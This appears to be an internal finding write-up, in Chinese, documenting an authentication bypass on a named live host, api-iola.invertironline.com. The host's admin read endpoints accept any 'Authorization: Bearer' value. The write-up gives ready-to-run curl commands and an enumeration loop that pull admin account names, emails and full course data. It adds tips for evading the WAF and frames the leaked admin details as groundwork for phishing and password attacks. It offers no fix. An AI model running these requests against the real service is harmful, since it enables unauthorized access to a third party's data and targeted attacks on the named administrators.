# api-iola 后台管理读端点仅校验 Authorization 前缀（Bearer <任意> 即放行）

目标：`https://api-iola.invertironline.com`（IOL Academy 管理台后端，FastAPI 风格 JSON 服务，CloudFront 前置）
发现：task#37 / finding#1354，severity medium

## 1. 机制与适用范围

| 请求 | 结果 |
|---|---|
| `GET /usuarios/` 无 Authorization | 401 / 30B `{"detail":"Not authenticated"}` |
| `GET /usuarios/` + `Authorization: Bearer test` | 200 / 业务 JSON（后台账号名单） |

- 这些读端点只判断 Authorization 头存在且以 `Bearer` 开头，**不解析签名/有效期**。
- 实测仅确认字面量 `test` 可用；由行为推断服务端未做令牌验签（未逐个枚举取值验证）。
- 写端点仍真验签（PUT 均 401），故仅为后台管理**数据读**的鉴权缺失，未取得写权限。
- 边界区分（勿混算）：
  - `/preguntas_frecuentes/` **不带任何头**即 200，属设计上的未鉴权暴露（见 KB `iola-preguntas-frecuentes-unauth-pagination-pii-export`）；
  - `/configuracion` **不带任何头**即 200（见 KB `api-iola-configuracion-unauth-leak-login-nul-username-oracle`）；
  - 本条只针对「无头 401、带 Bearer 前缀头 200」的端点集合。

## 2. 前置条件

- api-iola 443 公网可达；无需账号 / Cookie / 有效令牌。
- 本机有系统代理或 fake-ip 时，curl 必须 `--noproxy '*'`（否则代理页会造出假 200，本类第一误判源）。
- 请求间隔 3.5–5s，串行；先只读，不碰写端点。
- 路由清单可直接从同域公开 `/openapi.json` 取得。

## 3. 复现步骤

### 3.1 一击定性（阳性 + 阴性同轮对拍）

```bash
curl -sS --noproxy '*' -o u_on.json -w 'with=%{http_code}/%{size_download}\n' \
  -H 'Authorization: Bearer test' 'https://api-iola.invertironline.com/usuarios/'
curl -sS --noproxy '*' -o u_off.json -w 'without=%{http_code}/%{size_download}\n' \
  'https://api-iola.invertironline.com/usuarios/'
```

期望：

```
with=200/约200B
{"code":200,"usuarios":[
  {"username":"<ADMIN_USER_1>","email":"<EMAIL>","id":1},
  {"username":"<ADMIN_USER_2>","email":"<EMAIL>","id":2}]}
without=401/30B
{"detail":"Not authenticated"}
```

单账号：

```bash
curl -sS --noproxy '*' -w '\n%{http_code}/%{size_download}\n' \
  -H 'Authorization: Bearer test' 'https://api-iola.invertironline.com/usuarios/1'
# 200 / 91B {"code":200,"usuario":{"username":"<ADMIN_USER_1>","email":"<EMAIL>","id":1}}
```

### 3.2 同档读端点矩阵（全部只加 `Authorization: Bearer test`）

```bash
BASE='https://api-iola.invertironline.com'
for p in /usuarios/ /usuarios/1 /categorias '/categorias?inactivos=True' /categorias/7 \
         /profesores/ /banner '/banner?inactivos=True' /cursos_all /programas \
         /cursos/1109029 /programas/2 '/preguntas_frecuentes/?seccion=frecuentes'; do
  curl -sS --noproxy '*' -o /dev/null -w "$p => %{http_code}/%{size_download}\n" \
    -H 'Authorization: Bearer test' "$BASE$p"
  sleep 3.5
done
```

实测响应（参考基线）：

| 路径 | 状态/字节 | 内容 |
|---|---|---|
| /usuarios/ | 200 / ~200B | 后台账号 id=1,2（含明文邮箱） |
| /usuarios/1 | 200 / 91B | 单个后台账号 |
| /categorias | 200 / 308B | 分类列表 |
| /categorias?inactivos=True | 200 / 362B | 含 `estado=False` 的下线分类（如 id=11） |
| /categorias/7 | 200 / 74B | 单个分类 |
| /profesores/ | 200 / 5031B | 讲师全量 |
| /banner | 200 / 1198B | 线上横幅 |
| /banner?inactivos=True | 200 / 1740B | 含未上线横幅 |
| /cursos_all | 200 / 143772B | 全量课程（含已下线） |
| /programas | 200 / 234838B | 全量项目 |
| /cursos/1109029 | 200 / 5762B | 单课程详情 |
| /programas/2 | 200 / 102989B | 单项目详情 |
| /preguntas_frecuentes/?seccion=frecuentes | 200 / 5314B | 常见问题条目 |

### 3.3 写面边界对照（证明只拿到读）

```bash
curl -sS --noproxy '*' -X PUT -H 'Authorization: Bearer test' \
  -H 'Content-Type: application/json' -d '{}' \
  -w '\n%{http_code}/%{size_download}\n' "$BASE/categorias/11"

curl -sS --noproxy '*' -X PUT -H 'Authorization: Bearer test' \
  -H 'Content-Type: application/json' -d '{}' \
  -w '\n%{http_code}/%{size_download}\n' "$BASE/configuracion"
```

实测：

```
PUT /categorias/11  + Bearer test -> 401/30B  {"detail":"Not authenticated"}
PUT /configuracion  + Bearer test -> 401/43B  {"code":401,"error":"Acceso no autorizado"}
```

随后 `GET /categorias/11` → 200 且值未变化（证明写未生效）。

## 4. 判据

1. **必须做同 URL 带/不带头对拍**：401 → 200 才算绕过；单独一个 200 可能本来公开（如 /preguntas_frecuentes/）。
2. 响应体是业务 JSON（首字节 `{`、`content-type: application/json`），且含后端管理字段（username/email/estado/id 等）。
3. 写端点仍 401 → 边界为只读；不要因读到数据就宣称取得控制权。
4. 同域另有「无头即 200」的端点时，用响应 sha256 判定它们是否受 Authorization 影响，不要混进本条。

## 5. 常见失败原因

- **假 200**：命中本机代理页 / 前端 SPA 回落 → 查 `content-type` 与首字节是否为 `{`，并加 `--noproxy '*'`。
- **401**：目标已补鉴权，或该实例要求真实令牌；用 `/openapi.json` 看该端点 security 声明。
- **403/挑战页**：CDN/WAF 拦截，降速到 ≥3.5s、换普通浏览器 UA、必要时换出口。
- **空数组**：`?inactivos=True` 大小写敏感，需原样传参；也可能服务端过滤。

## 6. 影响

- 匿名导出后台管理员账号名与明文邮箱 → 为针对 <ADMIN_USER_1>/<ADMIN_USER_2> 的定向口令/钓鱼攻击提供账号面。
- 批量获取内容运营数据：`?inactivos=True` 的未上线横幅与下线分类、`/cursos_all` 全量课程（含下线）、`/programas` 全量项目。
- 定级 medium：不含口令、不含终端客户 PII、不含写权限。